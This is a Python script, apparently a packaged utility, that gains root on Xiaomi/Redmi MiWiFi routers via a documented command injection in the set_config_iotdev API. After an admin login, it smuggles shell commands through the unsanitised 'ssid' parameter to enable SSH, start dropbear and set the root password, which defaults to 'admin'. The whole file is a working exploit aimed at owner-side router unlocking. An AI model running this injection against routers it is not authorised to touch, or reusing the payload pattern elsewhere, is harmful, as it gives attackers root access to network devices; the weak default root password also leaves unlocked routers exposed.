#!/usr/bin/env python3
# /// script
# requires-python = ">=3.11"
# dependencies = []
# ///
"""Enable SSH on a Xiaomi/Redmi MiWiFi router without persisting it.

Uses the `api/misystem/set_config_iotdev` command injection documented in
https://www.right.com.cn/forum/thread-4046020-1-1.html:

    connect -s <ssid> -b <bssid> -u <user_id>

`ssid` is passed to the shell unsanitised, so a leading `-h;` turns the rest
into arbitrary root commands. We use it to whitelist dropbear's release
channel, set `ssh_en=1`, start dropbear, and (optionally) set the root
password. Nothing is written to bdata/crash, so a reboot or firmware upgrade
can disable SSH again -- re-run this script to bring it back.

Idempotent: safe to run repeatedly. It always reapplies the same state and
then verifies that TCP port 22 is reachable.

    uv run pkgs/_package/miwifi-enable-ssh/miwifi-enable-ssh.py 192.168.123.141
    miwifi-enable-ssh http://192.168.123.141/ 'admin-password'

The admin password may also come from $MIWIFI_PASSWORD; if omitted on a tty it
is prompted for, keeping it out of shell history. The script uses only the
standard library so the Nix wrapper needs no extra Python packages.
"""

from __future__ import annotations

import argparse
import getpass
import hashlib
import json
import os
import random
import socket
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

# Static key from the MiWiFi web UI's Encrypt.oldPwd().
LOGIN_KEY = "a2ffa5c9be07488bbb04a3a47d3c5f6a"

ENABLE_SSH_PAYLOAD = (
    "-h; nvram set ssh_en=1; nvram commit; "
    "sed -i 's/channel=.*/channel=\"debug\"/g' /etc/init.d/dropbear; "
    "/etc/init.d/dropbear start;"
)


class RouterError(RuntimeError):
    pass


def normalize_url(target: str) -> tuple[str, str]:
    """Return (base URL, hostname) for an IP, host, or URL."""
    if "://" not in target:
        target = "http://" + target
    parsed = urllib.parse.urlsplit(target)
    if not parsed.hostname:
        raise RouterError(f"invalid router address: {target!r}")
    base = f"{parsed.scheme}://{parsed.netloc}"
    return base, parsed.hostname


def request(url: str, data: bytes | None = None, timeout: float = 5.0) -> dict:
    headers = {"User-Agent": "miwifi-enable-ssh/1"}
    if data is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    req = urllib.request.Request(url, data=data, headers=headers)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as response:
            body = response.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        body = exc.read().decode("utf-8", "replace")
    except (urllib.error.URLError, TimeoutError) as exc:
        raise RouterError(f"cannot reach {url}: {exc}") from exc
    try:
        return json.loads(body)
    except json.JSONDecodeError as exc:
        raise RouterError(f"unexpected non-JSON response from {url}: {body[:120]!r}") from exc


def login(base: str, password: str, timeout: float) -> str:
    """Authenticate as admin and return the stok token."""
    # Current UI: SHA1(nonce + SHA1(password + key)).
    nonce = f"0_00:11:22:33:44:55_{int(time.time())}_{random.randrange(10000)}"
    inner = hashlib.sha1((password + LOGIN_KEY).encode()).hexdigest()
    digest = hashlib.sha1((nonce + inner).encode()).hexdigest()
    payload = urllib.parse.urlencode(
        {"username": "admin", "password": digest, "logtype": "2", "nonce": nonce}
    ).encode()
    rsp = request(f"{base}/cgi-bin/luci/api/xqsystem/login", payload, timeout)
    if rsp.get("code") == 0 and rsp.get("token"):
        return str(rsp["token"])

    # Older firmware also accepts the plaintext GET endpoint; keep as fallback.
    query = urllib.parse.urlencode({"username": "admin", "password": password})
    rsp = request(f"{base}/cgi-bin/luci/api/xqsystem/login?{query}", timeout=timeout)
    if rsp.get("code") == 0 and rsp.get("token"):
        return str(rsp["token"])
    raise RouterError(f"admin login failed: {rsp}")


def shell_quote(value: str) -> str:
    return "'" + value.replace("'", "'\\''") + "'"


def inject(base: str, token: str, shell: str, timeout: float) -> None:
    query = urllib.parse.urlencode(
        {"bssid": "Xiaomi", "user_id": "longdike", "ssid": shell}
    )
    url = f"{base}/cgi-bin/luci/;stok={token}/api/misystem/set_config_iotdev?{query}"
    rsp = request(url, timeout=timeout)
    if rsp.get("code") != 0:
        raise RouterError(f"injection rejected: {rsp}")


def ssh_reachable(host: str, port: int, timeout: float = 2.0) -> bool:
    try:
        with socket.create_connection((host, port), timeout=timeout):
            return True
    except OSError:
        return False


def wait_for_ssh(host: str, port: int, timeout: float) -> bool:
    deadline = time.monotonic() + timeout
    while time.monotonic() < deadline:
        if ssh_reachable(host, port):
            return True
        time.sleep(0.5)
    return False


def parse_args(argv: list[str]) -> argparse.Namespace:
    parser = argparse.ArgumentParser(
        prog="miwifi-enable-ssh",
        description="Enable (non-persistent) SSH on a Xiaomi/Redmi MiWiFi router.",
    )
    parser.add_argument("target", help="router IP or base URL, e.g. 192.168.123.141")
    parser.add_argument(
        "password",
        nargs="?",
        help="web admin password (or $MIWIFI_PASSWORD; prompted if omitted)",
    )
    parser.add_argument(
        "--root-password",
        default="admin",
        help="root password to set over SSH (default: admin)",
    )
    parser.add_argument(
        "--skip-root-password",
        action="store_true",
        help="leave the existing root password untouched",
    )
    parser.add_argument("--ssh-port", type=int, default=22, help="SSH port (default: 22)")
    parser.add_argument(
        "--timeout",
        type=float,
        default=15.0,
        help="seconds to wait for SSH to start (default: 15)",
    )
    return parser.parse_args(argv)


def main(argv: list[str]) -> int:
    args = parse_args(argv)
    base, host = normalize_url(args.target)

    password = args.password or os.environ.get("MIWIFI_PASSWORD")
    if not password:
        if sys.stdin.isatty():
            password = getpass.getpass("Router admin password: ")
        else:
            raise RouterError("admin password required (argument or $MIWIFI_PASSWORD)")
    if not password:
        raise RouterError("admin password must not be empty")

    already_open = ssh_reachable(host, args.ssh_port)
    token = login(base, password, timeout=args.timeout)

    # Reapply every time: the commands are idempotent and this also fixes the
    # state if a previous run only got partway through.
    inject(base, token, ENABLE_SSH_PAYLOAD, timeout=args.timeout)

    if not args.skip_root_password:
        q = shell_quote(args.root_password)
        pw_payload = f"-h; printf '%s\\n%s\\n' {q} {q} | passwd root;"
        inject(base, token, pw_payload, timeout=args.timeout)

    if not wait_for_ssh(host, args.ssh_port, args.timeout):
        raise RouterError(
            f"injection returned success but {host}:{args.ssh_port} is still closed; "
            "check the firmware version / router state and retry"
        )

    status = "already reachable" if already_open else "enabled"
    print(f"SSH {status}: ssh -o HostKeyAlgorithms=ssh-rsa -o PubkeyAcceptedAlgorithms=ssh-rsa root@{host} -p {args.ssh_port}")
    if not args.skip_root_password:
        print(f"root password: {args.root_password}")
    print("Non-persistent: a reboot or firmware upgrade may disable SSH again.")
    return 0


if __name__ == "__main__":
    try:
        raise SystemExit(main(sys.argv[1:]))
    except RouterError as exc:
        print(f"error: {exc}", file=sys.stderr)
        raise SystemExit(1)
